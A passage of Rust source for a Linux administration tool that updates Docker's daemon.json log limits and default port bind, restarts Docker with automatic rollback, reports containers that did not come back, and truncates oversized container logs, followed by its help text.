        bind_breaks.push_str(&format!(
            ". Meant to stay public (web port, or {}) but written without an address, so local takes them off the internet too \
             (listed again before anything is written): {}",
            EXCEPTION,
            pin.iter().filter_map(|p| p.split_once(':').map(|(name, _)| name)).collect::<Vec<_>>().join(", ")
        ));
    }
    if !opening.is_empty() {
        bind_breaks.push_str(&format!(
            ". all: these ports are private only through the default and open to everyone, past ufw, when their container next \
             starts: {} (publish them as \"127.0.0.1:<port>:<port>\" first)",
            opening.join(", ")
        ));
    }
    let bind = if !ask_bind || keeps_bind(&opts) {
        None
    } else {
        let now = match (bind_now.bridge, bind_now.networks) {
            (true, false) if networks => "local (docker run only)",
            (false, true) => "local (compose networks only)",
            (true, _) => "local",
            (false, false) => "all",
        };
        let Some(bind) = sys::resolve_value(
            &opts,
            &PromptSpec {
                flag: "--bind",
                label: "default bind",
                about: &bind_about,
                hint: "all (every interface: open to everyone, past ufw; Docker's default), local (127.0.0.1: this server only)",
                default: if bind_now.bridge || bind_now.networks { "local".into() } else { "all".into() },
                kind: ValueKind::Choice(BIND_CHOICES),
                optional: false,
                now: if real { now.into() } else { String::new() },
                why: "local makes a forgotten -p 5432:5432 private by default instead of open to the internet",
                breaks: &bind_breaks,
                advice: "local when only a reverse proxy faces the internet and its ports are published with an address; \
                         otherwise all, and publish private ports as 127.0.0.1:<port>:<port>",
                ask: "default address for published ports?",
            },
        ) else {
            return sys::cancelled();
        };
        Some(bind)
    };

    let answers = limits.as_ref().map(|(size, file)| (size.as_str(), file.as_str()));
    let (merged, taken_out) = match new_config(state.daemon_json.as_ref(), &state.dockerd, answers, bind.as_deref(), networks) {
        Ok(new) => new,
        Err(e) => util::fail(&format!("{}: {}", path, e)),
    };
    // Docker reads the file only when it starts, perhaps weeks from now: what it would refuse has to come up here
    let content = render_json(&merged);
    let checked = if real && state.engine == Engine::System { validate_text(&content, &state.dockerd.args) } else { Verdict::Unknown };
    if let Verdict::Rejected(why) = &checked {
        eprintln!("{}", color::gray(&sys::indent(content.trim_end())));
        util::fail(&format!("Docker would not start with this {}, so nothing was written: {}", path, why));
    }
    // nothing to write: the same document, or no file and nothing to put in one
    let unchanged = match &state.daemon_json {
        Some(doc) => *doc == merged,
        None => merged.as_object().is_some_and(Map::is_empty),
    };
    if real && unchanged {
        println!();
        println!("{} already up to date ({})", color::green("✓"), path);
        if state.pending_restart {
            println!("{} Docker has not read it yet, that needs: {}", color::gray("·"), color::yellow(&state.restart_cmd()));
        }
        return;
    }
    // what the restart does is decided by the daemon that runs now, not by the file being written
    let facts = state.restart_facts();
    let restart = if state.engine == Engine::System {
        let (restart_about, restart_breaks) = match &facts {
            Some(f) => (format!("restart dockerd now to apply: {}", f.effect()), f.breaks()),
            None => (
                "restart dockerd now to apply (running containers stop)".to_string(),
                "an outage; only containers with the restart policy always or unless-stopped come back by themselves".to_string(),
            ),
        };
        let advice = format!("no, and restart at a quiet time ({})", state.restart_cmd());
        let Some(restart) = sys::resolve_value(
            &opts,
            &PromptSpec {
                flag: "--restart",
                label: "restart docker",
                about: &restart_about,
                hint: "no (apply at the next restart), yes",
                default: "no".into(),
                kind: ValueKind::Choice(YES_NO),
                optional: false,
                why: "dockerd reads daemon.json when it starts; new log limits then apply to containers created after it",
                breaks: &restart_breaks,
                advice: &advice,
                ask: "restart docker now?",
                ..Default::default()
            },
        ) else {
            return sys::cancelled();
        };
        restart == "yes"
    } else {
        false
    };

    sys::print_answers();
    let to_local = bind.as_deref() == Some("local");
    let warn = |text: &str| warning(text).iter().for_each(|l| println!("{}", l));
    if to_local && !bind_now.bridge {
        println!();
        if affected.is_empty() {
            println!("{} no docker run container publishes a private port to everyone without an address", color::gray("·"));
        } else {
            warn(&closes(&affected));
        }
    }
    if to_local && !own_net.is_empty() {
        warn(&format!("not changed by this: {} ({})", own_net.join(", "), own_net_fix));
    }
    // the other direction opens ports: the ones that are private only because the default says so
    if bind.as_deref() == Some("all") && (bind_now.bridge || bind_now.networks) && !opening.is_empty() {
        println!();
        warn(&opens(&opening));
    }
    if to_local && !pin.is_empty() {
        warn(&format!(
            "meant to stay public (web port, or {}) but written without an address, so they follow the default too. Give them \
             an address first, or nobody outside reaches them: docker run from the container's next start{}",
            EXCEPTION,
            if networks { ", compose the next time its network is created (docker compose down, then up)" } else { "" }
        ));
        for line in &pin {
            println!("    {}", line);
        }
    }
    for f in &taken_out {
        warn(&format!("\"{}\" goes out of daemon.json: Docker gets {} as well, and does not start with both", f.key, f.describe()));
    }
    println!();
    if state.engine != Engine::System {
        let kind = if state.engine == Engine::Snap { "the snap" } else { "rootless Docker" };
        println!("sq writes only the settings of the system's Docker, and this is {}. Put this into {}:", kind, color::cyan(&path));
        println!("{}", color::gray(&sys::indent(content.trim_end())));
        println!("then: {}", color::yellow(&state.restart_cmd()));
        if opts.dry_run {
            return println!("{}", color::gray("dry run: nothing changed"));
        }
        std::process::exit(1);
    }
    let copy = if state.daemon_json.is_some() { color::gray("(previous copy: daemon.json.sq-bak)") } else { color::gray("(new file)") };
    println!("will write {} {}:", color::cyan(&path), copy);
    println!("{}", color::gray(&sys::indent(content.trim_end())));
    match &checked {
        Verdict::Valid => println!("{} dockerd --validate: Docker starts with it", color::green("✓")),
        // the file of now is untested as well: going back to it may not bring Docker back
        _ if real && restart && state.pending_restart && state.daemon_json.is_some() => warn(&format!(
            "this Docker can't check the file before it is used (dockerd --validate came with Docker 23), and it has not read the {} of \
             now either: that one was changed after Docker started. If Docker refuses something in it, no container runs until it is \
             repaired",
            path
        )),
        _ if real => {
            println!("{} this Docker can't check the file before it is used (dockerd --validate came with Docker 23)", color::gray("·"))
        }
        _ => {}
    }
    if restart {
        println!("then: {}", color::yellow(&state.restart_cmd()));
        if let Some(f) = &facts {
            effect_lines(f).iter().for_each(|l| println!("{}", l));
            // with --rm, stopping deletes the volumes without a name too
            let gone = |c: &&Container| c.running && c.auto_remove && !f.live_restore && !c.unnamed_volumes().is_empty();
            data_notes(&containers.iter().filter(gone).collect::<Vec<_>>(), false).iter().for_each(|l| println!("  {}", l));
        }
    }
    if !sys::confirm_apply(&opts, "write daemon.json now?") {
        return;
    }
    if !sys::sudo_validate() {
        std::process::exit(1);
    }
    if restart {
        history::after_undo(RESTART);
    } else {
        history::stays("Docker reads daemon.json only when it starts");
    }
    let quoted = util::shell_single_quote(&path);
    let backup = util::shell_single_quote(&format!("{}.sq-bak", path));
    // -L: the file can be a link (into a repository with the configuration), and a copy of the link would hold nothing
    if state.daemon_json.is_some() && !sys::run_shown(&sys::sudo(&format!("cp -aL {} {}", quoted, backup))) {
        std::process::exit(1);
    }
    if let Err(e) = sys::write_root_file(&path, &content) {
        util::fail(&e);
    }
    println!("{} wrote {}", color::green("✓"), path);

    if restart {
        let undo = if state.daemon_json.is_some() { format!("cp -a {} {}", backup, quoted) } else { format!("rm -f {}", quoted) };
        let before: Vec<&Container> = containers.iter().filter(|c| c.running).collect();
        let back = restart_docker(&state, &undo);
        if state.containers.is_none() {
            println!(
                "{} the containers could not be listed before the restart: look whether all of them came back ({})",
                color::yellow("⚠"),
                state.engine.cli("ps -a")
            );
        }
        report_running(&before, state.engine, !opts.yes);
        report_revived(containers, state.engine);
        if !back {
            std::process::exit(1);
        }
    } else {
        println!("{} applies after: {}", color::gray("·"), color::yellow(&state.restart_cmd()));
    }
    // a Docker without containers has nothing to follow up
    let used = state.containers.as_ref().is_none_or(|list| !list.is_empty());
    if used && limits.is_some() {
        let first = if restart { "" } else { "after that restart, " };
        println!(
            "{} existing containers keep their old log settings until they are created again: {}docker compose up -d --force-recreate \
             --no-deps <service> ({})",
            color::gray("·"),
            first,
            STAYS
        );
        let old: Vec<&Container> = containers.iter().filter(|c| c.running && unlimited(c)).collect();
        if !old.is_empty() {
            println!("  without any limit until then: {}", old.iter().map(|c| c.name.as_str()).collect::<Vec<_>>().join(", "));
            again_for_logs(&old, containers).iter().for_each(|l| println!("  {}", l));
        }
    }
    let bind_changed = bind_defaults(effective(Some(&merged), &state.dockerd.next).as_ref()) != bind_now;
    if used && bind_changed {
        let since = if restart { "" } else { ", once Docker was restarted" };
        println!("{} docker run containers follow the default bind when they (re)start{}", color::gray("·"), since);
        if to_local && networks {
            println!(
                "{} compose projects follow it once their network is created again: docker compose down, then docker compose up -d ({})",
                color::gray("·"),
                STAYS_NAMED
            );
            let theirs: Vec<&Container> = containers
                .iter()
                .filter(|c| c.running && c.compose.is_some() && !c.default_bridge() && !c.default_bound.is_empty())
                .collect();
            before_down_and_up(&theirs, containers).iter().for_each(|l| println!("  {}", l));
        } else if to_local {
            println!(
                "{} compose projects are not covered by {}: publish their private ports as 127.0.0.1:<port>:<port>",
                color::gray("·"),
                state.version_label()
            );
        }
    }
}

/// Docker runs after a restart. The command alone doesn't tell: `service docker restart` ends before dockerd is up.
fn came_up(state: &DockerState) -> bool {
    // what it did before the restart says nothing about now
    SILENT.store(false, Ordering::Relaxed);
    let ask = sys::sudo(&format!("timeout -k 3 10 docker {}version --format '{{{{.Server.Version}}}}'", this_socket()));
    let since = Instant::now();
    while since.elapsed() < Duration::from_secs(40) {
        if sys::command_exists("docker") && !sys::exec_capture(&ask).0 {
            return true;
        }
        std::thread::sleep(Duration::from_secs(1));
    }
    // no answer on the usual socket: the API can be on another address only, so a dockerd that stays up counts
    if state.no_systemd { dockerd_pid(Engine::System).is_some() } else { sys::unit_active("docker.service") }
}

/// Restart Docker with the new daemon.json. When it does not come up, `undo` brings the previous file back and Docker is
/// started again with that: no containers at all is worse than the old settings.
fn restart_docker(state: &DockerState, undo: &str) -> bool {
    let restart = state.restart_cmd();
    if sys::run_shown(&restart) && came_up(state) {
        println!("{} restarted docker", color::green("✓"));
        return true;
    }
    eprintln!("{} Docker did not start with the changed {}", color::bold_red("error:"), state.config());
    let (_, said) = sys::exec_capture(&sys::sudo("journalctl -u docker -t dockerd -n 3 -q --no-pager -o cat 2>/dev/null"));
    if !said.trim().is_empty() {
        eprintln!("{}", color::gray(&sys::indent(said.trim())));
    }
    if !sys::run_shown(&sys::sudo(undo)) {
        eprintln!(
            "{} the previous settings could not be put back. By hand: {}, then {}",
            color::bold_red("error:"),
            sys::sudo(undo),
            restart
        );
        return false;
    }
    history::taken_back("Docker did not start with it");
    // after a few failed starts systemd refuses to try again
    let _ = sys::exec_capture(&sys::sudo("systemctl reset-failed docker.service docker.socket 2>/dev/null"));
    if sys::run_shown(&restart) && came_up(state) {
        eprintln!("{} the previous settings are back, and Docker runs with them again", color::yellow("⚠"));
    } else {
        let log = if state.no_systemd { "tail -n 50 /var/log/docker.log" } else { "journalctl -u docker -n 50" };
        eprintln!(
            "{} the previous settings are back, but Docker still does not start. Its log: {}",
            color::bold_red("error:"),
            sys::sudo(log)
        );
    }
    false
}

/// How a changed daemon.json is put to use, as the history keeps it.
pub const RESTART: &str = "systemctl restart docker";

fn effect_lines(facts: &RestartFacts) -> Vec<String> {
    let as_now = (facts.live_restore || facts.not_back() == 0) && facts.revived.is_empty();
    let mark = if as_now { color::gray("·") } else { color::yellow("⚠") };
    sys::bullet(0, &mark, &facts.effect())
}

/// `sq linux history undo` of a change of daemon.json: the file goes back, and Docker restarts like it does for an
/// update.
pub struct UndoRestart(DockerState);

impl UndoRestart {
    /// `None`: there is no Docker of the system here (any more).
    pub fn load() -> Option<Self> {
        let state = load_state();
        (state.installed && !state.client_only && state.outside.is_none() && state.engine == Engine::System).then_some(Self(state))
    }

    /// What it does to the containers and their ports, for the plan. `old`: the copy of daemon.json that comes back,
    /// `None` when there was no file. `restart`: Docker restarts right away (when it doesn't, the history itself says
    /// that the file counts from its next start on).
    pub fn effect(&self, old: Option<&str>, restart: bool) -> Vec<String> {
        let mut out = match self.0.restart_facts() {
            _ if !restart => Vec::new(),
            Some(facts) if self.0.running => effect_lines(&facts),
            _ => vec![format!("{} Docker does not run now: it reads the file when it starts", color::gray("·"))],
        };
        let doc = old.and_then(sys::read_file_maybe_root).and_then(|text| parse_daemon_json(&text, None).ok());
        out.extend(self.bind_effect(doc.as_ref()));
        out
    }

    /// The ports that open or close because the old file has another default bind than the one of now.
    fn bind_effect(&self, old: Option<&Value>) -> Vec<String> {
        let now = bind_defaults(self.0.effective().as_ref());
        let then = bind_defaults(effective(old, &self.0.dockerd.next).as_ref());
        let follows = |bridge: bool, networks: bool| -> Vec<Container> {
            let list = self.0.containers.iter().flatten();
            list.filter(|c| if c.default_bridge() { bridge } else { networks }).cloned().collect()
        };
        let opening = default_private(&follows(now.bridge && !then.bridge, now.networks && !then.networks));
        let closing = default_published(&follows(!now.bridge && then.bridge, false), true);
        let mut out = Vec::new();
        if !opening.is_empty() {
            out.extend(warning(&opens(&opening)));
        }
        if !closing.is_empty() {
            out.extend(warning(&closes(&closing)));
        }
        out
    }

    /// Would Docker start with this copy of the old file?
    pub fn check(&self, copy: &str) -> Result<(), String> {
        match validate_file(copy, &self.0.dockerd.args) {
            Verdict::Rejected(why) => Err(why),
            _ => Ok(()),
        }
    }

    /// Restart Docker with the old file. `false`: it did not start, and the settings it had until now are back. `kept`
    /// is a copy of those, `None` when there was no file.
    pub fn run(&self, kept: Option<&str>, ask: bool) -> bool {
        if !self.0.running {
            return true;
        }
        let path = util::shell_single_quote(self.0.config());
        let undo = kept.map_or(format!("rm -f {}", path), |copy| format!("cp -a {} {}", util::shell_single_quote(copy), path));
        let before: Vec<&Container> = self.0.containers.iter().flatten().filter(|c| c.running).collect();
        let back = restart_docker(&self.0, &undo);
        report_running(&before, Engine::System, ask);
        report_revived(self.0.containers.as_deref().unwrap_or_default(), Engine::System);
        back
    }
}

/// Right after its start every container looks fine: a program that can't work with the new settings (or never could)
/// ends seconds later.
const SECOND_LOOK: Duration = Duration::from_secs(5);

/// What became of the containers that ran before a restart.
#[derive(Default)]
struct AfterRestart<'a> {
    /// Not running any more, or gone.
    down: Vec<&'a Container>,
    /// Start and end again and again: `docker ps` lists those as well.
    crashing: Vec<&'a Container>,
    /// Ended once, and Docker started them again: often a program that was faster than its database.
    once: Vec<&'a Container>,
}

impl<'a> AfterRestart<'a> {
    /// `now`: every container there is.
    fn of(before: &[&'a Container], now: &[Container]) -> Self {
        let mut out = Self::default();
        for c in before {
            let Some(n) = now.iter().find(|n| n.name == c.name) else {
                out.down.push(c);
                continue;
            };
            // Docker counts from 0 again when it starts a container, and one that kept running has its process still
            let ended = if n.pid == c.pid { 0 } else { n.restart_count };
            match (n.status.as_str(), n.running, ended) {
                ("restarting", _, _) | (_, true, 2..) => out.crashing.push(c),
                (_, false, _) => out.down.push(c),
                (_, true, 1) => out.once.push(c),
                _ => {}
            }
        }
        out
    }
}

/// Every container of `before` as it is after the restart. `None`: Docker gives no answer.
fn look_twice(before: &[&Container]) -> Option<Vec<Container>> {
    let now = list_containers()?;
    let started = |c: &&Container| now.iter().any(|n| n.name == c.name && n.pid != c.pid);
    if !before.iter().any(started) {
        return Some(now);
    }
    std::thread::sleep(SECOND_LOOK);
    list_containers().or(Some(now))
}

/// Say which containers did not come back after a restart, instead of leaving it to be noticed later. `ask`: offer to
/// start them. Never without asking: one of them can be a job that must not run a second time.
fn report_running(before: &[&Container], engine: Engine, ask: bool) {
    // Swarm and Kubernetes start new ones under new names
    let before: Vec<&Container> = before.iter().filter(|c| c.service.is_empty() && !c.pod).copied().collect();
    if before.is_empty() {
        return;
    }
    let Some(now) = look_twice(&before) else {
        println!("{} Docker gives no answer: look whether the containers came back ({})", color::yellow("⚠"), engine.cli("ps -a"));
        return;
    };
    let AfterRestart { down, crashing, once } = AfterRestart::of(&before, &now);
    if !crashing.is_empty() {
        let names = crashing.iter().map(|c| c.name.as_str()).collect::<Vec<_>>();
        println!("{} start and end again and again: {}", color::yellow("⚠"), names.join(", "));
        println!("  the log says why: {}", color::yellow(&engine.cli(&format!("logs --tail 30 {}", names[0]))));
    } else if down.is_empty() {
        println!("{} all {} container(s) are running again", color::green("✓"), before.len());
    }
    if !once.is_empty() {
        let names = once.iter().map(|c| c.name.as_str()).collect::<Vec<_>>();
        println!("{} ended once after the start, and Docker started it again: {}", color::gray("·"), names.join(", "));
        println!("  does it stay up? {}", color::yellow(&engine.cli("ps")));
    }
    if down.is_empty() {
        return;
    }
    let names =
        |gone: bool, sep: &str| down.iter().filter(|c| c.auto_remove == gone).map(|c| c.name.as_str()).collect::<Vec<_>>().join(sep);
    if down.iter().any(|c| !c.auto_remove) {
        println!("{} not running after the restart: {}", color::yellow("⚠"), names(false, ", "));
        let start = engine.cli(&format!("start {}", names(false, " ")));
        if ask && sys::stdin_is_terminal() && sys::ask_yes_no("start them again?", true) == Some(true) {
            sys::run_shown(&start);
        } else {
            println!("  start them: {}", color::yellow(&start));
        }
    }
    if down.iter().any(|c| c.auto_remove) {
        println!("{} gone (started with --rm): {}  {}", color::yellow("⚠"), names(true, ", "), color::gray("(run them again)"));
    }
}

/// Name the containers that were stopped (`before`: all of them, as they were) and run since Docker started again.
fn report_revived(before: &[Container], engine: Engine) {
    let stopped: Vec<&Container> = before.iter().filter(|c| starts_with_docker(c)).collect();
    if stopped.is_empty() {
        return;
    }
    let now = list_containers().unwrap_or_default();
    let revived: Vec<&str> = stopped.iter().filter(|c| now.iter().any(|n| n.running && n.id == c.id)).map(|c| c.name.as_str()).collect();
    if !revived.is_empty() {
        println!("{} stopped before, and running now by their restart policy: {}", color::yellow("⚠"), revived.join(", "));
        println!("  to stop one for good: {}", color::yellow(&keep_down(revived[0], engine)));
    }
}

/// `sudo docker update --restart no db-old && sudo docker stop db-old`
fn keep_down(name: &str, engine: Engine) -> String {
    format!("{} && {}", engine.cli(&format!("update --restart no {}", name)), engine.cli(&format!("stop {}", name)))
}

/// The logs to empty (bigger than `limit`), and big ones that are left alone. A running container with a size limit is
/// one of those: after the first rotation Docker writes on at its old place in the file, so emptying it leaves a hole of
/// zero bytes that breaks `docker logs` for good.
pub fn clean_targets(containers: &[Container], limit: u64) -> (Vec<&Container>, Vec<&Container>) {
    let big = containers.iter().filter(|c| !c.path.is_empty() && c.bytes.is_some_and(|b| b > limit));
    big.partition(|c| !(c.running && c.max_size.is_some()))
}

/// The containers to restart after their logs were emptied, in the order to do it. One that uses the network of another
/// (`--network container:vpn`) loses it when that one restarts: it is restarted too, after it. Left out: paused ones,
/// and those of Swarm and Kubernetes, which replace a stopped container.
pub fn restart_order<'a>(all: &'a [Container], emptied: &[&Container]) -> Vec<&'a Container> {
    let can = |c: &Container| c.running && c.status != "paused" && c.service.is_empty() && !c.pod;
    let was_emptied = |c: &Container| emptied.iter().any(|e| e.name == c.name);
    let host = |c: &Container| c.network.strip_prefix("container:").and_then(|id| all.iter().find(|h| h.id == id || h.name == id));
    let mut out: Vec<&Container> = Vec::new();
    loop {
        let before = out.len();
        for c in all.iter().filter(|c| can(c)) {
            let listed = |x: &Container| out.iter().any(|o| o.name == x.name);
            let owner = host(c);
            // wait for the owner of its network, when that one is restarted as well
            let too_early = owner.is_some_and(|h| can(h) && was_emptied(h) && !listed(h));
            if !listed(c) && !too_early && (was_emptied(c) || owner.is_some_and(listed)) {
                out.push(c);
            }
        }
        if out.len() == before {
            return out;
        }
    }
}

/// `web, torrent (uses the network of vpn), api (unhealthy now)`
fn describe_restart(order: &[&Container], all: &[Container]) -> String {
    let note = |c: &Container| {
        let owner = c.network.strip_prefix("container:").and_then(|id| all.iter().find(|h| h.id == id || h.name == id));
        match owner {
            Some(owner) => format!(" (uses the network of {})", owner.name),
            None if c.health == "unhealthy" => " (unhealthy now)".to_string(),
            None => String::new(),
        }
    };
    order.iter().map(|c| format!("{}{}", c.name, note(c))).collect::<Vec<_>>().join(", ")
}

fn run_clean(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &["--larger-than", "--restart-containers"], &[]);
    if opts.help {
        return print_help();
    }
    let real = sys::require_linux(opts.dry_run);
    let state = if real {
        sys::prepare_root_reads(false);
        let s = load_state();
        require_docker(&s);
        if s.engine == Engine::Podman {
            util::fail("the docker command here is Podman: its logs are in the journal, or in files it limits itself (log_size_max)");
        }
        if s.containers.is_none() {
            util::fail(if s.silent {
                "Docker gives no answer: sq linux docker review says what to look at"
            } else {
                "cannot list containers (docker not running, or no root / docker group)"
            });
        }
        s
    } else {
        DockerState::default()
    };
    let containers: &[Container] = state.containers.as_deref().unwrap_or(&[]);
    let with_log: Vec<&Container> = containers.iter().filter(|c| !c.path.is_empty()).collect();
    if real && with_log.iter().any(|c| c.bytes.is_none()) && !sys::root_reads_available() {
        util::fail("cannot read the container log sizes (they need root)");
    }
    let unknown: Vec<&str> = with_log.iter().filter(|c| c.bytes.is_none()).map(|c| c.name.as_str()).collect();
    let total: u64 = containers.iter().filter_map(|c| c.bytes).sum();
    println!("{}  container logs {}", color::bold_green("docker"), color::cyan(&sys::format_size(total)));
    if !unknown.is_empty() {
        println!("{} log size unknown, skipped (file missing?): {}", color::yellow("⚠"), unknown.join(", "));
    }

    let hangs = state.log_hangs();
    let Some(threshold) = sys::resolve_value(
        &opts,
        &PromptSpec {
            flag: "--larger-than",
            label: "truncate logs larger than",
            about: "empty the log file of every container whose log is bigger than this",
            hint: "100M, 500M, 1G",
            default: DEFAULT_TRUNCATE.into(),
            kind: ValueKind::Size,
            optional: false,
            why: "frees the space right away; set a max-size (sq linux docker update) so the logs don't grow back",
            breaks: if hangs {
                "those containers lose their log history, and docker logs --tail hangs for the ones that run until they are restarted \
                 (asked next)"
            } else {
                "those containers lose their log history"
            },
            advice: "100M",
            ask: "truncate logs larger than?",
            ..Default::default()
        },
    ) else {
        return sys::cancelled();
    };
    let (targets, limited) = clean_targets(containers, sys::parse_size(&threshold).unwrap_or(u64::MAX));
    let skipped = || {
        if limited.is_empty() {
            return;
        }
        let list = limited.iter().map(|c| format!("{} {}", c.name, sys::format_size(c.bytes.unwrap_or(0)))).collect::<Vec<_>>();
        let text = format!(
            "left alone: {}: running with a size limit, and emptying such a log breaks docker logs. To do it anyway: docker stop <name>, \
             this command, docker start <name>",
            list.join(", ")
        );
        sys::bullet(0, &color::gray("·"), &text).iter().for_each(|l| println!("{}", l));
    };
    if targets.is_empty() {
        sys::print_answers();
        println!();
        skipped();
        println!("{} no container log to empty is larger than {}", color::green("✓"), threshold);
        return;
    }

    // the containers that run on with an emptied log; one in a restart loop opens its log anew all by itself
    let live: Vec<&Container> = targets.iter().filter(|c| c.running && c.status != "restarting" && hangs).copied().collect();
    let order = restart_order(containers, &live);
    let names = order.iter().map(|c| c.name.as_str()).collect::<Vec<_>>().join(" ");
    let restart = if order.is_empty() {
        false
    } else {
        let about = format!("restart the containers whose log is emptied while they run: {}", describe_restart(&order, containers));
        let advice = format!("no at a busy time: they run on normally, and docker restart {} later does the same", names);
        let breaks = match in_memory(&order).as_slice() {
            [] => "a short outage of each one. No container is created again, so all data stays, also with --rm".to_string(),
            lost => format!(
                "a short outage of each one, and what they keep in memory only (tmpfs) is lost: {}. Everything else stays: no container \
                 is created again, also with --rm",
                lost.join(", ")
            ),
        };
        let Some(answer) = sys::resolve_value(
            &opts,
            &PromptSpec {
                flag: "--restart-containers",
                label: "restart containers",
                about: &about,
                hint: "no, yes",
                default: "no".into(),
                kind: ValueKind::Choice(YES_NO),
                optional: false,
                why: "Docker goes on looking for the end of the old, longer log: until the container restarts, docker logs --tail hangs \
                      and keeps a CPU core busy, and -f shows nothing new (the same in docker compose logs and dashboards)",
                breaks: &breaks,
                advice: &advice,
                ask: "restart them after emptying the logs?",
                ..Default::default()
            },
        ) else {
            return sys::cancelled();
        };
        answer == "yes"
    };
    sys::print_answers();
    println!();
    println!("will truncate:");
    for c in &targets {
        let trouble = match (c.running, c.status.as_str(), c.health.as_str()) {
            (true, "restarting", _) => "restarts again and again",
            (true, _, "unhealthy") => "unhealthy",
            _ => "",
        };
        let save = format!("  {}: its log can say why, save it first (docker logs {} > {}.log 2>&1)", trouble, c.name, c.name);
        let save = if trouble.is_empty() { String::new() } else { color::yellow(&save) };
        println!("  {} {}{}", c.name, color::gray(&sys::format_size(c.bytes.unwrap_or(0))), save);
    }
    skipped();
    if restart {
        println!("then: {}", color::yellow(&state.engine.cli(&format!("restart {}", names))));
    }
    if !sys::confirm_apply(&opts, "truncate these logs now?") {
        return;
    }
    let paths = targets.iter().map(|c| util::shell_single_quote(&c.path)).collect::<Vec<_>>().join(" ");
    // -c: a container that is gone by now is no error
    let truncate = format!("truncate -c -s 0 {}", paths);
    // the files of rootless Docker belong to the user
    let own = state.engine == Engine::Rootless;
    if !own && !sys::sudo_validate() {
        std::process::exit(1);
    }
    if !sys::run_shown(&if own { truncate } else { sys::sudo(&truncate) }) {
        std::process::exit(1);
    }
    let freed: u64 = targets.iter().filter_map(|c| c.bytes).sum();
    println!("{} freed {}", color::green("✓"), sys::format_size(freed));
    let warn = |text: &str| sys::bullet(0, &color::yellow("⚠"), text).iter().for_each(|l| println!("{}", l));
    let mut done = true;
    if restart {
        done = sys::run_shown(&state.engine.cli(&format!("restart {}", names)));
        report_running(&order, state.engine, false);
    } else if !order.is_empty() {
        let (hang, along): (Vec<&Container>, Vec<&Container>) = order.iter().partition(|c| live.iter().any(|l| l.name == c.name));
        let list = |l: &[&Container]| l.iter().map(|c| c.name.as_str()).collect::<Vec<_>>().join(", ");
        let shared = if along.is_empty() { String::new() } else { format!(" ({}: shares the network of another one)", list(&along)) };
        warn(&format!(
            "until these containers restart, docker logs --tail hangs for them and keeps a CPU core busy, and -f shows nothing new (the \
             same in docker compose logs and dashboards): {}. At a quiet time: docker restart {}{}",
            list(&hang),
            names,
            shared
        ));
    }
    let others: Vec<String> = live
        .iter()
        .filter(|c| !order.iter().any(|o| o.name == c.name))
        .map(|c| {
            if c.service.is_empty() {
                format!("{} ({})", c.name, c.status)
            } else {
                format!("{} (docker service update --force {})", c.name, util::shell_word(&c.service))
            }
        })
        .collect();
    if !others.is_empty() {
        let what = if restart { "docker logs --tail still hangs for these" } else { "the same goes for these" };
        warn(&format!("{}, which sq does not restart: {}", what, others.join(", ")));
    }
    if !done {
        std::process::exit(1);
    }
}

pub fn print_help() {
    let actions = color::bold_green("actions:");
    let update_opts = color::bold_green("update options:");
    let clean_opts = color::bold_green("clean options:");
    let common = color::bold_green("common options:");
    let examples = color::bold_green("examples:");
    util::print(format!(
        r#"
info : container log size limits (daemon.json log-opts), log cleanup, image age, what containers expose, what
       they may do to this server, and where their data is
usage: sq linux docker [show|review|update|clean] [options]

{actions}
  show      (default) log driver, max-size / max-file, options on dockerd's command line, each
            container's log limit and size; each container's image and when it was built; published
            ports and who can reach them, default bind, Docker API, docker group, AppArmor, host access
  review    start:    a daemon.json that Docker does not start with (bad JSON, an option its command line
                      sets too), settings not in effect yet, a Docker version without security fixes;
            logs:     unlimited json-file logs, containers created before the limit, big log totals;
            reboot:   running containers without a restart policy, or started with --rm;
            data:     databases that keep their data in a volume without a name or inside the container;
            images:   built more than 6 months ago (no fixes since), or a newer one that is on this server
                      but not in use;
            exposure: ports published to everyone (they bypass ufw; databases fail), also on this server's
                      own public address and by Swarm services, the Docker API on TCP;
            rights:   privileged containers, dangerous capabilities, important host folders a container
                      can write to, Docker sockets, host network / PID, docker group, AppArmor unused
  update    merge log-opts max-size / max-file and the default bind into {DAEMON_JSON} (other keys are
            kept, a copy goes to daemon.json.sq-bak), checked before it is written; optionally restart
            docker. If Docker does not start with it, the previous file comes back
  clean     empty container log files larger than a size

{update_opts}
  --max-size <size>      rotate each log file at this size, e.g. 10M, 50M  (default: current or 10M)
  --max-file <1-100>     files kept per container; at least 2 where Docker packs the old ones (log driver
                         local, or compress in log-opts)                   (default: current or 3)
  --bind <all|local>     address for ports published without one: local = 127.0.0.1 (this host only),
                         all = every interface (Docker's default)          (default: current)
                         local covers docker run, and with Docker 24+ the compose networks created afterwards;
                         -y without --bind leaves the address settings as they are
  --restart <yes|no>     restart docker now: containers stop unless live-restore is on, and only those with
                         the restart policy always / unless-stopped come back by themselves  (default: no)

{clean_opts}
  --larger-than <size>   empty logs bigger than this                       (default: 100M)
  --restart-containers <yes|no>
                         restart the containers whose log was emptied while they run: until then docker logs
                         --tail hangs for them (Docker 23+). No container is created again, so all data
                         stays, also with --rm, except what is in memory only (tmpfs)
                                                                           (default: no, also with -y)

{common}
  -y, --yes          no prompts: use flag values or defaults and apply without confirmation
  --dry-run          preview and stop (also runs on macOS)
  --no-sudo          show/review: never ask for the sudo password
  -h, --help         show this help message

note: log limits apply to containers created after the change: create existing ones again (review shows the
      command for each compose project, with the files it was started with). Volumes stay, files written inside a container are lost, and
      a new docker run starts with an empty volume where the old one had a volume without a name (review
      names those). The default bind applies to a docker run container when it (re)starts, and to a compose
      project when its network is created (docker compose down, then up -d); ports published with an
      address ("0.0.0.0:443:443", "127.0.0.1:5432:5432") keep it.
      An option on dockerd's command line (systemd unit, drop-in, /etc/default/docker) can't be in
      daemon.json too: Docker would not start. sq says where it is set and leaves it there.
      The snap and rootless Docker: update prints what to put into their own daemon.json. Podman: only
      show and review.

{examples}
  sq linux docker
  sq linux docker review
  sq linux docker update --max-size 10M --max-file 3
  sq linux docker update --bind local --restart yes
  sq linux docker clean --larger-than 500M --restart-containers yes"#
    ));
}

#[cfg(test)]
mod tests {
    use super::super::finding::plain;
    use super::*;
    use serde_json::json;

    #[test]
    fn test_unused_image_bytes_ignores_layers_shared_with_images_in_use() {
        // Docker 20.10: `docker system df` said "Images 99.69MB reclaimable (99%)" with every image but one in use;
        // `docker system prune -a -f` freed 20MB, the unique size of the unused image
